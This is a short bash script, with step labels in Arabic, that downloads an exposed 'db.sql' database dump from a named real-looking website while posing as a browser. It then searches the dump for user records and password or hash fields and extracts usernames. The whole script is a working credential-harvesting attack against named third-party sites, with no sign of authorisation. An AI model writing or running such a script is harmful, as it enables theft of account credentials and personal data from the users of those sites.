#!/bin/bash
SITE2="https://ahmed-fadl.com"
SITE1="https://mohamed-saad-elmomaiz.com"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

echo "=== 1. تنزيل db.sql من الموقع الثاني ==="
curl -s -L -A "$UA" "$SITE2/db.sql" -o ahmed_db.sql
echo "حجم الملف: $(ls -lh ahmed_db.sql | awk '{print $5}')"

echo -e "\n=== 2. البحث عن بيانات المستخدمين (INSERT INTO users) ==="
grep -iE "INSERT INTO.*users" ahmed_db.sql | head -5

echo -e "\n=== 3. البحث عن كلمات المرور المشفرة ==="
grep -iE "password|passwd|hash" ahmed_db.sql | head -15

echo -e "\n=== 4. استخراج أسماء المستخدمين (إن وجدت) ==="
grep -iE "INSERT INTO.*users" ahmed_db.sql | grep -oE "\('[^']+',\s*'[^']+'" | head -10
